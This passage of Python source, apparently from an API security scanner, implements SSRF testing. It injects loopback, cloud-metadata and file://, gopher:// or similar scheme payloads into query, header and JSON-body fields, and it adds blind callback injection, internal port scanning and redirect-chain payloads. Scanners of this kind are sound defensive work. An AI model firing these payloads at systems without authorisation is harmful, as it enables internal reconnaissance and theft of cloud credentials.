                    # Non-error response to a dangerous scheme probe → SSRF_SCHEME_BYPASS (HIGH).
                    # This catches cases where the server fetched the URL but didn't reflect
                    # file-system signatures (Requirement 5.4, 2.6).
                    self.logger.warning(
                        "Potential scheme-bypass SSRF detected",
                        endpoint=endpoint_url,
                        scheme=scheme_probe.scheme,
                        injection_point=injection_type,
                        status_code=result.status_code,
                    )
                    bypass_finding = self._new_finding(
                        id="",
                        category="SSRF_SCHEME_BYPASS",
                        owasp_category="API7",
                        severity=Severity.HIGH,
                        endpoint=endpoint_url,
                        method=method,
                        status_code=result.status_code,
                        response_size=(len(result.content) if result.content is not None else 0),
                        response_time=result.elapsed,
                        evidence=(
                            f"Dangerous URL scheme '{scheme_probe.scheme}://' returned a "
                            f"non-error response ({result.status_code}) via "
                            f"{injection_type} injection, indicating the server may "
                            f"have processed the scheme-based payload."
                        ),
                        recommendation=(
                            "Disable support for dangerous URL schemes (file://, ftp://, "
                            "gopher://, dict://, sftp://, ldap://) in server-side fetchers. "
                            "Allow-list only http:// and https:// for outbound requests."
                        ),
                        payload=f"{injection_type}={payload}",
                    )
                    deduped = self._dedup_finding(bypass_finding, scheme_probe.scheme)
                    if deduped is not None:
                        findings.append(deduped)

        # 3. JSON body injection (POST/PUT/PATCH only; gated by config.body_injection
        #    and safe_mode inside the method itself).
        body_findings = await self._test_body_injection(
            endpoint_url, method, internal_probes, scheme_probes
        )
        findings.extend(body_findings)

        # 4. Out-of-band / blind SSRF injection (gated by config.callback_url
        #    inside the method itself).
        oob_findings = await self._test_oob_injection(endpoint_url, method)
        findings.extend(oob_findings)

        return findings

    def _build_probe_headers(self, probe: "InternalProbe", payload: str) -> dict[str, str]:
        """Build the header dict for an InternalProbe injection.

        Merges the standard SSRF-prone headers (each set to *payload*) with any
        provider-specific extra headers carried by the probe (e.g.
        ``Metadata-Flavor: Google`` for GCP).  Extra headers override the
        probe payload on any key collision, which is intentional: provider
        headers must take their specific values rather than the SSRF payload.
        """
        headers = dict.fromkeys(SSRF_PRONE_HEADERS, payload)
        if probe.extra_headers:
            headers.update(probe.extra_headers)
        return headers

    async def _test_body_injection(
        self,
        endpoint_url: str,
        method: str,
        internal_probes: "list[InternalProbe]",
        scheme_probes: "list[SchemeProbe]",
    ) -> "list[Finding]":
        """JSON body injection for POST/PUT/PATCH endpoints (Requirement 3).

        For each JSON body field name in ``JSON_BODY_FIELDS``, this method
        injects every ``InternalProbe`` and ``SchemeProbe`` payload as a
        single-key JSON body ``{field_name: probe.payload}`` with
        ``Content-Type: application/json``.

        **Method resolution** (in order of priority):
        1. If ``config.body_injection_methods`` is non-empty, those methods are
           used for every body probe regardless of the endpoint's own method.
           This lets the operator force POST/PUT/PATCH probes on endpoints the
           discovery engine only saw as GET (the most common real-world scenario
           where the API accepts a URL in a JSON body on a POST endpoint but the
           discovery only exercised GET).
        2. Otherwise, ``method`` is used — but only when it is in
           ``{POST, PUT, PATCH}``.

        Early-return guards (in order):
        1. ``safe_mode=True`` — body injection is a state-changing operation;
           skip entirely (Requirement 3.4, 10.2).
        2. ``body_injection=False`` — feature is opt-in; skip unless explicitly
           enabled (Requirement 3.3).
        3. After method resolution, if the effective method set is empty (i.e.
           the endpoint method is not POST/PUT/PATCH and no override is
           configured), return immediately.

        Each finding is routed through ``_dedup_finding()`` before being
        collected. Evidence clearly identifies the injection type as ``"body"``
        and includes the specific field name and HTTP method used
        (Requirements 3.5, 13.3).

        Args:
            endpoint_url: The target endpoint URL.
            method: The HTTP method recorded by the discovery engine for this
                endpoint. Used as a fallback when ``body_injection_methods``
                is empty.
            internal_probes: Probe list from ``_build_probe_set()``.
            scheme_probes: Scheme probe list from ``_build_probe_set()``.

        Returns:
            A (possibly empty) list of deduplicated :class:`Finding` objects.
        """
        # Guard 1: Safe mode skips all body-injection probes (Req 3.4, 10.2).
        if self.config.safe_mode:
            return []

        # Guard 2: Body injection is opt-in (Req 3.3).
        if not self.config.body_injection:
            return []

        # --- Method resolution ---
        # If the operator supplied explicit body_injection_methods, use them.
        # This is the fix for the common case where discovery only sees the
        # endpoint as GET but the API actually accepts a URL in a POST body.
        body_methods_override = [
            m.upper() for m in (self.config.body_injection_methods or []) if m.strip()
        ]
        if body_methods_override:
            # Operator-forced methods: only keep the body-carrying ones.
            effective_methods = [m for m in body_methods_override if m in {"POST", "PUT", "PATCH"}]
            if not effective_methods:
                self.logger.debug(
                    "body_injection_methods configured but none are POST/PUT/PATCH; "
                    "skipping body injection",
                    endpoint=endpoint_url,
                    configured=body_methods_override,
                )
                return []
        else:
            # Fallback: use the endpoint's own method if it is body-carrying.
            if method.upper() not in {"POST", "PUT", "PATCH"}:
                return []
            effective_methods = [method.upper()]

        findings: list[Finding] = []
        # JSON Content-Type header required for body injection probes.
        json_content_type_header = {"Content-Type": "application/json"}

        for probe_method in effective_methods:
            # Resolve body fields: spec-aware when a SpecSchema is available,
            # generic JSON_BODY_FIELDS otherwise.
            body_fields = self._build_ssrf_body_fields(endpoint_url, probe_method)

            self.logger.debug(
                "Running body injection probes",
                endpoint=endpoint_url,
                method=probe_method,
                body_fields=len(body_fields),
                internal_probes=len(internal_probes),
                scheme_probes=len(scheme_probes),
            )

            # --- InternalProbe body injection ---
            for field_name in body_fields:
                for probe in internal_probes:
                    body = {field_name: probe.payload}
                    result = await self._probe(
                        endpoint_url,
                        probe_method,
                        headers=json_content_type_header,
                        json=body,
                    )

                    raw_finding = self._analyze_internal_response(
                        endpoint_url,
                        probe_method,
                        probe.payload,
                        result,
                        injection_point="body",
                    )
                    if raw_finding is None:
                        continue

                    # Enrich evidence with the field name and method used (Req 3.5, 13.3).
                    raw_finding.evidence = f"[body:{field_name}] {raw_finding.evidence}"
                    # Enrich payload field to record injection type, method and field name.
                    raw_finding.payload = f"body[{field_name}]={probe.payload}"
                    raw_finding.method = probe_method

                    # Apply the same category/severity overrides as _test_endpoint.
                    status_code = result.status_code if result is not None else 0
                    is_2xx = 200 <= status_code < 300
                    signature_matched = (
                        self._match_signature(
                            self._response_text(result) if result else "",
                            INTERNAL_TARGET_SIGNATURES,
                        )
                        is not None
                    )

                    if probe.is_bypass and (signature_matched or is_2xx):
                        raw_finding.category = "SSRF_SCHEME_BYPASS"
                        raw_finding.severity = Severity.HIGH
                        raw_finding.recommendation = (
                            "Blocklist-based SSRF filters can be evaded with IP-encoding "
                            "bypass variants (decimal, octal, hex, IPv6). Use an explicit "
                            "allow-list of permitted outbound targets instead of a deny-list."
                        )
                    elif probe.logical_target in CLOUD_METADATA_TARGETS and signature_matched:
                        raw_finding.category = "SSRF_CLOUD_METADATA"
                        raw_finding.severity = Severity.CRITICAL
                        raw_finding.recommendation = (
                            "Cloud instance metadata endpoints are reachable via SSRF body "
                            "injection. Block outbound access to 169.254.169.254 and "
                            "metadata.google.internal at the network layer, and use IMDSv2 "
                            "(token-required) on AWS instances."
                        )

                    deduped = self._dedup_finding(raw_finding, probe.logical_target)
                    if deduped is not None:
                        findings.append(deduped)

            # --- SchemeProbe body injection ---
            for field_name in body_fields:
                for scheme_probe in scheme_probes:
                    body = {field_name: scheme_probe.payload}
                    result = await self._probe(
                        endpoint_url,
                        probe_method,
                        headers=json_content_type_header,
                        json=body,
                    )

                    # Check for file-system signature first (FILE_PROTOCOL_ACCESS).
                    file_finding = self._analyze_file_response(
                        endpoint_url,
                        probe_method,
                        scheme_probe.payload,
                        result,
                        injection_point="body",
                    )

                    if file_finding is not None:
                        # Enrich evidence and payload with body-injection context.
                        file_finding.evidence = f"[body:{field_name}] {file_finding.evidence}"
                        file_finding.payload = f"body[{field_name}]={scheme_probe.payload}"
                        deduped = self._dedup_finding(file_finding, scheme_probe.scheme)
                        if deduped is not None:
                            findings.append(deduped)

                    elif result is not None and result.status_code < 500:
                        # Non-error response to a dangerous scheme → SSRF_SCHEME_BYPASS (HIGH).
                        self.logger.warning(
                            "Potential scheme-bypass SSRF via body injection detected",
                            endpoint=endpoint_url,
                            scheme=scheme_probe.scheme,
                            field_name=field_name,
                            status_code=result.status_code,
                        )
                        bypass_finding = self._new_finding(
                            id="",
                            category="SSRF_SCHEME_BYPASS",
                            owasp_category="API7",
                            severity=Severity.HIGH,
                            endpoint=endpoint_url,
                            method=probe_method,
                            status_code=result.status_code,
                            response_size=(
                                len(result.content) if result.content is not None else 0
                            ),
                            response_time=result.elapsed,
                            evidence=(
                                f"[body:{field_name}] Dangerous URL scheme "
                                f"'{scheme_probe.scheme}://' injected into JSON body field "
                                f"'{field_name}' via {probe_method} returned a non-error "
                                f"response ({result.status_code}), indicating the server "
                                f"may have processed the scheme-based payload."
                            ),
                            recommendation=(
                                "Disable support for dangerous URL schemes (file://, ftp://, "
                                "gopher://, dict://, sftp://, ldap://) in server-side fetchers. "
                                "Allow-list only http:// and https:// for outbound requests, and "
                                "validate JSON body fields that accept URLs."
                            ),
                            payload=f"body[{field_name}]={scheme_probe.payload}",
                        )
                        deduped = self._dedup_finding(bypass_finding, scheme_probe.scheme)
                        if deduped is not None:
                            findings.append(deduped)

        return findings

    async def _test_oob_injection(
        self,
        endpoint_url: str,
        method: str,
    ) -> "list[Finding]":
        """Out-of-band / blind SSRF detection via callback URL injection (Req 4).

        Injects the operator-supplied ``config.callback_url`` into every
        standard injection point and emits ``SSRF_BLIND`` (CRITICAL) when the
        server appears to have fetched the callback URL without reflecting its
        content — heuristic: 2xx response + no ``INTERNAL_TARGET_SIGNATURES``
        match.

        Injection points (in order):
        1. All ``SSRF_QUERY_PARAMS`` — GET-style query params, any HTTP method.
        2. All ``SSRF_PRONE_HEADERS`` — any HTTP method.
        3. All ``JSON_BODY_FIELDS`` — only when ``method`` is POST/PUT/PATCH
           *and* ``safe_mode`` is ``False``.

        Because the module cannot poll the operator's listener directly, the
        ``recommendation`` field explicitly instructs the operator to check
        their Burp Collaborator / Interactsh listener for incoming DNS/HTTP
        requests triggered by the injected URL (Req 4.4, design §4 OOB note).

        All findings are routed through ``_dedup_finding()`` using
        ``logical_target=self.config.callback_url``.

        Args:
            endpoint_url: The target endpoint URL.
            method: The HTTP method associated with the endpoint.

        Returns:
            A (possibly empty) list of deduplicated :class:`Finding` objects.
        """
        findings: list[Finding] = []

        # OAST: inject unique per-payload subdomains for out-of-band confirmation.
        # Correlation and findings happen later in _correlate_oast(); nothing is
        # emitted inline here.
        if self._oast is not None:
            await self._inject_oast_payloads(endpoint_url, method)

        # Inline heuristic path (Req 4.2): requires an operator-supplied callback
        # URL. With OAST-only and no callback_url there is nothing more to do here.
        if not self.config.callback_url:
            return findings

        callback_url: str = self.config.callback_url

        OOB_RECOMMENDATION = (
            "Check your out-of-band (OOB) listener (e.g. Burp Collaborator, Interactsh) "
            "for incoming DNS or HTTP requests triggered by the injected callback URL. "
            "A hit on the listener confirms blind SSRF. Remediate by validating and "
            "allow-listing all outbound request targets, and disabling unused URL-fetch "
            "features in the application."
        )

        def _is_blind_hit(result: Response | None) -> bool:
            """True when response is 2xx with no reflected internal-target content."""
            if result is None:
                return False
            if not (200 <= result.status_code < 300):
                return False
            body = self._response_text(result)
            return self._match_signature(body, INTERNAL_TARGET_SIGNATURES) is None

        def _make_blind_finding(
            injection_type: str,
            param_name: str,
            status_code: int,
            response_size: int,
            response_time: float,
        ) -> Finding:
            return self._new_finding(
                id="",
                category="SSRF_BLIND",
                owasp_category="API7",
                severity=Severity.CRITICAL,
                endpoint=endpoint_url,
                method=method,
                status_code=status_code,
                response_size=response_size,
                response_time=response_time,
                evidence=(
                    f"Potential blind SSRF via {injection_type} injection. "
                    f"Callback URL '{callback_url}' was injected into "
                    f"{injection_type} '{param_name}' and the server returned a "
                    f"2xx response ({status_code}) without reflecting internal-target "
                    f"content, suggesting the server may have fetched the callback URL."
                ),
                recommendation=OOB_RECOMMENDATION,
                payload=f"{injection_type}[{param_name}]={callback_url}",
            )

        # 1. Query parameter injection (any method) (Req 4.1)
        for param in SSRF_QUERY_PARAMS:
            result = await self._probe(
                endpoint_url,
                method,
                params={param: callback_url},
            )
            if _is_blind_hit(result):
                self.logger.warning(
                    "Potential blind SSRF via query param injection",
                    endpoint=endpoint_url,
                    param=param,
                    status_code=result.status_code,
                )
                finding = _make_blind_finding(
                    injection_type="query",
                    param_name=param,
                    status_code=result.status_code,
                    response_size=len(result.content) if result.content is not None else 0,
                    response_time=result.elapsed,
                )
                deduped = self._dedup_finding(finding, callback_url)
                if deduped is not None:
                    findings.append(deduped)

        # 2. Header injection (any method) (Req 4.1)
        for header in SSRF_PRONE_HEADERS:
            result = await self._probe(
                endpoint_url,
                method,
                headers={header: callback_url},
            )
            if _is_blind_hit(result):
                self.logger.warning(
                    "Potential blind SSRF via header injection",
                    endpoint=endpoint_url,
                    header=header,
                    status_code=result.status_code,
                )
                finding = _make_blind_finding(
                    injection_type="header",
                    param_name=header,
                    status_code=result.status_code,
                    response_size=len(result.content) if result.content is not None else 0,
                    response_time=result.elapsed,
                )
                deduped = self._dedup_finding(finding, callback_url)
                if deduped is not None:
                    findings.append(deduped)

        # 3. JSON body injection (POST/PUT/PATCH only, safe_mode must be False) (Req 4.1)
        if method.upper() in {"POST", "PUT", "PATCH"} and not self.config.safe_mode:
            json_content_type_header = {"Content-Type": "application/json"}
            for field_name in JSON_BODY_FIELDS:
                result = await self._probe(
                    endpoint_url,
                    method,
                    headers=json_content_type_header,
                    json={field_name: callback_url},
                )
                if _is_blind_hit(result):
                    self.logger.warning(
                        "Potential blind SSRF via JSON body injection",
                        endpoint=endpoint_url,
                        field_name=field_name,
                        status_code=result.status_code,
                    )
                    finding = _make_blind_finding(
                        injection_type="body",
                        param_name=field_name,
                        status_code=result.status_code,
                        response_size=len(result.content) if result.content is not None else 0,
                        response_time=result.elapsed,
                    )
                    deduped = self._dedup_finding(finding, callback_url)
                    if deduped is not None:
                        findings.append(deduped)

        return findings

    async def _test_port_scan(
        self,
        endpoint_url: str,
        method: str,
    ) -> "list[Finding]":
        """Internal port scanning via SSRF probes (Requirements 7.1–7.5, 2.5, 10.3).

        Injects ``http://127.0.0.1:{port}/`` payloads into every ``SSRF_QUERY_PARAMS``
        for each port in ``config.scan_ports``, then uses timing and status-code
        differentials to detect open internal ports.

        Early-return guards (in order):
        1. ``allow_port_scan=False`` — port scanning is opt-in; skip (Req 7.2).
        2. ``safe_mode=True`` — port scanning is aggressive; skip in safe mode (Req 10.3).
        3. ``scan_ports`` empty — nothing to scan; log a WARNING and return [] (Req 7.3).

        Detection heuristic — ``SSRF_PORT_SCAN`` (MEDIUM) is emitted when:
        - Response status is outside the 4xx range (``< 400 or >= 500``), OR
        - Response time is more than 2000 ms below the median response time across
          all port probes (fast response relative to peers suggests the port is open
          while unreachable ports time out).

        Evidence includes: endpoint, port number, status code, response time in ms,
        and the computed median response time (Req 13.1).

        Args:
            endpoint_url: The target endpoint URL.
            method: The HTTP method associated with the endpoint.

        Returns:
            A (possibly empty) list of :class:`Finding` objects — one per detected
            open port after deduplication.
        """
        # Guard 1: port scanning is gated by allow_port_scan (Req 7.2).
        if not self.config.allow_port_scan:
            return []

        # Guard 2: skip in safe mode (Req 10.3).
        if self.config.safe_mode:
            return []

        # Guard 3: no ports configured — warn and bail (Req 7.3).
        if not self.config.scan_ports:
            self.logger.warning(
                "Port scan requested but scan_ports is empty; skipping",
                endpoint=endpoint_url,
            )
            return []

        # Collect (port, status_code, response_time_ms) for every probe.
        results: list[tuple[int, int, float]] = []

        for port in self.config.scan_ports:
            payload = f"http://127.0.0.1:{port}/"
            # Inject into each query param and take the first non-None response
            # (or None if all fail).
            response: Response | None = None
            for param in SSRF_QUERY_PARAMS:
                response = await self._probe(
                    endpoint_url,
                    method,
                    params={param: payload},
                )
                if response is not None:
                    break

            if response is not None:
                # Convert elapsed (seconds float from httpx) to milliseconds.
                response_time_ms = (response.elapsed or 0.0) * 1000.0
                results.append((port, response.status_code, response_time_ms))
            else:
                # Treat a complete failure (connection error / timeout) as a very
                # long response time so it does not skew the median downward.
                results.append((port, 0, 30_000.0))

        if not results:
            return []

        # Compute median response time across the full port set.
        all_times = [r[2] for r in results]
        median_ms: float = statistics.median(all_times)

        findings: list[Finding] = []

        for port, status_code, response_time_ms in results:
            # Emit when status is outside the 4xx range OR the response was
            # notably faster than the median (open port responds quickly while
            # unreachable ports hit the timeout ceiling).
            status_outside_4xx = status_code < 400 or status_code >= 500
            timing_anomaly = response_time_ms < (median_ms - 2000.0)

            if not (status_outside_4xx or timing_anomaly):
                continue

            # Skip probes that produced no response at all (status 0) unless
            # there is a genuine timing anomaly — status 0 means connection
            # failure, not an open port.
            if status_code == 0 and not timing_anomaly:
                continue

            self.logger.warning(
                "Potential open internal port detected via SSRF",
                endpoint=endpoint_url,
                port=port,
                status_code=status_code,
                response_time_ms=response_time_ms,
                median_ms=median_ms,
            )

            payload_str = f"http://127.0.0.1:{port}/"
            finding = self._new_finding(
                id="",
                category="SSRF_PORT_SCAN",
                owasp_category="API7",
                severity=Severity.MEDIUM,
                endpoint=endpoint_url,
                method=method,
                status_code=status_code,
                response_size=0,
                response_time=response_time_ms / 1000.0,
                evidence=(
                    f"Internal port {port} appears reachable via SSRF probe "
                    f"(http://127.0.0.1:{port}/). "
                    f"Status code: {status_code}. "
                    f"Response time: {response_time_ms:.1f} ms. "
                    f"Median response time across all probed ports: {median_ms:.1f} ms. "
                    f"Endpoint: {endpoint_url}."
                ),
                recommendation=(
                    "Internal services reachable via SSRF may expose sensitive data or "
                    "allow lateral movement. Enforce an outbound allow-list that restricts "
                    "the server to only fetching permitted external URLs. Block loopback "
                    "(127.0.0.1, ::1) and RFC-1918 addresses at the network layer."
                ),
                payload=f"query={payload_str}",
            )
            deduped = self._dedup_finding(finding, f"127.0.0.1:{port}")
            if deduped is not None:
                findings.append(deduped)

        return findings

    async def _test_redirect_chain(
        self,
        endpoint_url: str,
        method: str,
        internal_probes: "list[InternalProbe]",
    ) -> "list[Finding]":
        """Redirect-chain SSRF detection (Requirements 8.1–8.3, 10.4).

        Tests for open-redirect-based SSRF by injecting two redirect-chain
        payload variants per internal probe into every ``SSRF_QUERY_PARAMS``
        and every ``SSRF_PRONE_HEADERS`` entry:

        1. **Credentials-prefix** — ``http://{probe.logical_target}@external.ssrf.test/``
           Exploits servers that parse the userinfo component before resolving the
           host, causing them to fetch the internal target instead of the external one.

        2. **Query-redirect** — ``http://external.ssrf.test/?next=http://{probe.logical_target}/``
           Exploits open redirectors where the server follows a redirect to the
           internal target encoded in a query parameter.

        When a response body matches any ``INTERNAL_TARGET_SIGNATURES`` entry the
        method emits ``SSRF_INTERNAL_ACCESS`` (CRITICAL) with evidence that names the
        specific redirect-chain technique used (Req 8.3).

        Early-return guards (in order):
        1. ``allow_port_scan=False`` — redirect-chain is an aggressive probe; skip
           when aggressive mode is not enabled (Req 8.2).
        2. ``safe_mode=True`` — skip redirect-chain probes even when aggressive mode
           is on (Req 10.4).

        All findings are routed through ``_dedup_finding()`` before being collected.

        Args:
            endpoint_url: The target endpoint URL.
            method: The HTTP method associated with the endpoint.
            internal_probes: Probe list from ``_build_probe_set()``.

        Returns:
            A (possibly empty) list of deduplicated :class:`Finding` objects.
        """
        # Guard 1: redirect-chain is an aggressive probe — skip when not opted in (Req 8.2).
        if not self.config.allow_port_scan:
            return []

        # Guard 2: safe mode always skips redirect-chain probes (Req 10.4).
        if self.config.safe_mode:
            return []

        findings: list[Finding] = []

        for probe in internal_probes:
            target = probe.logical_target

            # Build the two redirect-chain payload variants (Req 8.1).
            payloads = [
                (
                    f"http://{target}@external.ssrf.test/",
                    "credentials-prefix redirect-chain",
                ),
                (
                    f"http://external.ssrf.test/?next=http://{target}/",
                    "query-redirect redirect-chain",
                ),
            ]

            for payload, technique in payloads:
                for injection_type, probe_kwargs in (
                    (
                        "query",
                        {"params": dict.fromkeys(SSRF_QUERY_PARAMS, payload)},
                    ),
                    (
                        "header",
                        {"headers": dict.fromkeys(SSRF_PRONE_HEADERS, payload)},
                    ),
                ):
                    result = await self._probe(endpoint_url, method, **probe_kwargs)

                    if result is None:
                        continue

                    body = self._response_text(result)
                    matched = self._match_signature(body, INTERNAL_TARGET_SIGNATURES)

                    if matched is None:
                        continue

                    self.logger.warning(
                        "Potential redirect-chain SSRF detected",
                        endpoint=endpoint_url,
                        technique=technique,
                        injection_point=injection_type,
                        payload=payload,
                        matched_signature=matched,
                        status_code=result.status_code,
                    )

                    finding = self._new_finding(
                        id="",
                        category="SSRF_INTERNAL_ACCESS",
                        owasp_category="API7",
                        severity=Severity.CRITICAL,
                        endpoint=endpoint_url,
                        method=method,
                        status_code=result.status_code,
                        response_size=(len(result.content) if result.content is not None else 0),
                        response_time=result.elapsed,
                        evidence=(
                            f"Internal target content reached via {technique} "
                            f"({injection_type} injection). "
                            f"Payload: '{payload}'. "
                            f"Signature matched: '{matched}'. "
                            f"Status: {result.status_code}."
                        ),
                        recommendation=(
                            "Redirect-chain SSRF allows attackers to reach internal targets "
                            "by exploiting open redirectors or URL-parsing ambiguities (e.g. "
                            "userinfo@ prefix). Validate and allow-list all outbound request "
                            "targets, disable automatic redirect following in server-side HTTP "
                            "clients, and reject URLs containing userinfo components or "
                            "redirect parameters pointing to internal addresses."
                        ),
                        payload=f"{injection_type}={payload}",
                    )

                    deduped = self._dedup_finding(finding, target)
                    if deduped is not None:
                        findings.append(deduped)

        return findings

    def _dedup_finding(self, finding: Finding, logical_target: str) -> Finding | None:
        """Deduplicate findings by ``(endpoint_url, category, logical_target)``.

        This implements the deduplication tracker described in design §8 and
        required by Requirement 12.5. At most one Finding object is emitted per
        unique ``(endpoint, category, logical_target)`` combination within a
        single ``execute_tests`` call.

        Args:
            finding: The candidate finding to emit.
            logical_target: Canonical target string used as the third key
                component (e.g. ``"127.0.0.1"`` for all bypass variants).

        Returns:
            The *finding* unchanged when it is the first occurrence, or
            ``None`` when it is a duplicate (the new payload is appended to the
            existing finding's ``payload`` field separated by ``" | "``).
        """
        key = (finding.endpoint, finding.category, logical_target)
        if key in self._emitted:
            # Merge the new payload into the already-emitted finding.
            existing = self._emitted_findings[key]
            existing.payload = f"{existing.payload} | {finding.payload}"
            return None
        # First occurrence — record and pass through.
        self._emitted.add(key)
        self._emitted_findings[key] = finding
        return finding

    def _build_ssrf_body_fields(
        self,
        endpoint_url: str,
        method: str,
        imported_request: "Any | None" = None,
    ) -> list[str]:
        """Resolve body field names via the priority chain (highest → lowest):

        1. ``extra_body_fields`` from ``--ssrf-body-field``
        2. ``url_like_fields`` from an ``ImportedRequest`` (Burp/HAR)
        3. OpenAPI/Swagger spec fields for this endpoint
        4. ``JSON_BODY_FIELDS`` generic fallback

        Deduplication preserves first-seen order.
        """
        seen: set = set()
        result: list[str] = []

        def _add(fields):
            for f in fields:
                if f not in seen:
                    seen.add(f)
                    result.append(f)

        # 1. Explicit user-supplied fields (highest priority).
        _add(self.config.extra_body_fields or [])

        # 2. Import-source detected fields.
        if imported_request is not None:
            _add(getattr(imported_request, "url_like_fields", []) or [])

        # 3. Spec-aware fields (only when no imported_request provided).
        if imported_request is None and self.spec_schema is not None:
            from urllib.parse import urlsplit

            path = urlsplit(endpoint_url).path or "/"
            operation = self.spec_schema.operation_for(path, method)
            if operation is not None:
                schema = operation.request_body_schema
                if schema and isinstance(schema.get("properties"), dict):
                    declared_props = list(schema["properties"].keys())
                    ssrf_prone_set = set(JSON_BODY_FIELDS)
                    URL_KEYWORDS = {
                        "url",
                        "uri",
                        "host",
                        "endpoint",
                        "target",
                        "webhook",
                        "callback",
                        "redirect",
                        "link",
                        "href",
                        "src",
                        "source",
                        "dest",
                        "destination",
                        "fetch",
                        "import",
                        "feed",
                        "avatar",
                        "image",
                        "thumbnail",
                    }
                    spec_fields = [
                        f
                        for f in declared_props
                        if f in ssrf_prone_set or any(kw in f.lower() for kw in URL_KEYWORDS)
                    ]
                    _add(spec_fields)

        # 4. Generic fallback.
        _add(JSON_BODY_FIELDS)

        return result

    def _load_import_sources(self) -> "list[Any]":
        """Load all import sources and return a combined list of ImportedRequests.

        Raises ``ImportSourceError`` before any probes if a file is missing or
        unparseable (Requirement 12).
        """
        from utils.import_sources import BurpXmlImporter, HarImporter

        imported: list[Any] = []

        if self.config.burp_xml_path:
            self.logger.info(
                "Loading Burp XML import source",
                path=self.config.burp_xml_path,
            )
            burp_parser = BurpXmlImporter(self.config.burp_xml_path)
            reqs = burp_parser.parse()
            self.logger.info(
                "Burp XML loaded",
                path=self.config.burp_xml_path,
                requests_count=len(reqs),
            )
            imported.extend(reqs)

        if self.config.har_path:
            self.logger.info(
                "Loading HAR import source",
                path=self.config.har_path,
            )
            har_parser = HarImporter(self.config.har_path)
            reqs = har_parser.parse()
            self.logger.info(
                "HAR loaded",
                path=self.config.har_path,
                requests_count=len(reqs),
            )
            imported.extend(reqs)

        return imported

    async def _test_imported_request(
        self,
        imported_req: "Any",
        base_url: str,
        internal_probes: list[InternalProbe],
        scheme_probes: list[SchemeProbe],
    ) -> list[Finding]:
        """Full_Replay_Mode: probe an endpoint derived from an ImportedRequest.

        The original headers (auth, cookies, etc.) are preserved in every probe
        request. The body is reconstructed from the original with only URL-like
        field values replaced by each SSRF payload; non-URL fields keep their
        original values (Requirement 9).

        Args:
            imported_req: An ``ImportedRequest`` from Burp XML or HAR.
            base_url: The ``--target`` base URL to combine with the request path.
            internal_probes: Probe set from ``_build_probe_set()``.
            scheme_probes: Scheme probe set from ``_build_probe_set()``.

        Returns:
            List of deduplicated Finding objects.
        """
        method = imported_req.method

        # Safe mode: skip state-changing methods (Requirement 9.5).
        if self.config.safe_mode and method in STATE_CHANGING_METHODS:
            self.logger.debug(
                "Skipping imported request in safe mode",
                method=method,
                path=imported_req.path,
            )
            return []

        # No body → no body injection to do.
        if imported_req.body is None:
            return []

        # Build the full probe URL: target base + imported path (Requirement 10).
        # Strip scheme and host from the path if it is a full URL (Req 10.3).
        from urllib.parse import urlsplit, urlunsplit

        _path_parts = urlsplit(imported_req.path)
        if _path_parts.scheme and _path_parts.netloc:
            # Full URL — keep only path and query string.
            _raw_path = urlunsplit(("", "", _path_parts.path, _path_parts.query, ""))
        else:
            _raw_path = imported_req.path
        # Join without double slashes (Req 10.4): strip trailing slash from base,
        # ensure the path has a leading slash.
        probe_url = base_url.rstrip("/") + "/" + _raw_path.lstrip("/")

        # Resolve body fields with the imported request at priority level 2.
        body_fields = self._build_ssrf_body_fields(probe_url, method, imported_req)
        if not body_fields:
            return []

        findings: list[Finding] = []
        # Merge original headers as the base; add Content-Type if missing.
        # The imported request carries its own auth/cookie headers (Req 9.1), so
        # we temporarily clear the module-level auth context to prevent it from
        # overwriting the imported request's Authorization header.
        base_headers = dict(imported_req.headers)
        if not any(k.lower() == "content-type" for k in base_headers):
            base_headers["Content-Type"] = "application/json"

        _saved_auth = getattr(self.http_client, "current_auth_context", None)
        try:
            self.http_client.current_auth_context = None
        except AttributeError:
            _saved_auth = None

        try:
            for field_name in body_fields:
                for probe in internal_probes:
                    # Full-replay body: original fields + injected value.
                    body = dict(imported_req.body)
                    body[field_name] = probe.payload

                    result = await self._probe(
                        probe_url,
                        method,
                        headers=base_headers,
                        json=body,
                    )

                    raw_finding = self._analyze_internal_response(
                        probe_url, method, probe.payload, result, "body"
                    )
                    if raw_finding is None:
                        continue

                    raw_finding.evidence = f"[replay:body:{field_name}] {raw_finding.evidence}"
                    raw_finding.payload = f"body[{field_name}]={probe.payload}"
                    raw_finding.method = method

                    status_code = result.status_code if result is not None else 0
                    is_2xx = 200 <= status_code < 300
                    sig_matched = (
                        self._match_signature(
                            self._response_text(result) if result else "",
                            INTERNAL_TARGET_SIGNATURES,
                        )
                        is not None
                    )

                    if probe.is_bypass and (sig_matched or is_2xx):
                        raw_finding.category = "SSRF_SCHEME_BYPASS"
                        raw_finding.severity = Severity.HIGH
                        raw_finding.recommendation = (
                            "Blocklist-based SSRF filters can be evaded with IP-encoding "
                            "bypass variants. Use an explicit allow-list."
                        )
                    elif probe.logical_target in CLOUD_METADATA_TARGETS and sig_matched:
                        raw_finding.category = "SSRF_CLOUD_METADATA"
                        raw_finding.severity = Severity.CRITICAL
                        raw_finding.recommendation = (
                            "Cloud instance metadata reachable via Full_Replay_Mode SSRF. "
                            "Block 169.254.169.254 at the network layer and use IMDSv2."
                        )

                    deduped = self._dedup_finding(raw_finding, probe.logical_target)
                    if deduped is not None:
                        findings.append(deduped)

                # BUG-008/010 fix: scheme_probes must be nested inside
                # `for field_name in body_fields` — not at the same level.
                # Previously this loop was outside field_name's scope and only
                # used the last value of field_name from the internal_probes pass.
                for scheme_probe in scheme_probes:
                    body = dict(imported_req.body)
                    body[field_name] = scheme_probe.payload

                    result = await self._probe(
                        probe_url,
                        method,
                        headers=base_headers,
                        json=body,
                    )

                    file_finding = self._analyze_file_response(
                        probe_url, method, scheme_probe.payload, result, "body"
                    )
                    if file_finding is not None:
                        file_finding.evidence = (
                            f"[replay:body:{field_name}] {file_finding.evidence}"
                        )
                        file_finding.payload = f"body[{field_name}]={scheme_probe.payload}"
                        deduped = self._dedup_finding(file_finding, scheme_probe.scheme)
                        if deduped is not None:
                            findings.append(deduped)
                    elif result is not None and result.status_code < 500:
                        bypass_finding = self._new_finding(
                            id="",
                            category="SSRF_SCHEME_BYPASS",
                            owasp_category="API7",
                            severity=Severity.HIGH,
                            endpoint=probe_url,
                            method=method,
                            status_code=result.status_code,
                            response_size=(
                                len(result.content) if result.content is not None else 0
                            ),
                            response_time=result.elapsed,
                            evidence=(
                                f"[replay:body:{field_name}] Scheme '{scheme_probe.scheme}://' "
                                f"via Full_Replay_Mode returned {result.status_code}."
                            ),
                            recommendation=(
                                "Disable dangerous URL schemes in server-side fetchers. "
                                "Allow-list only http:// and https://."
                            ),
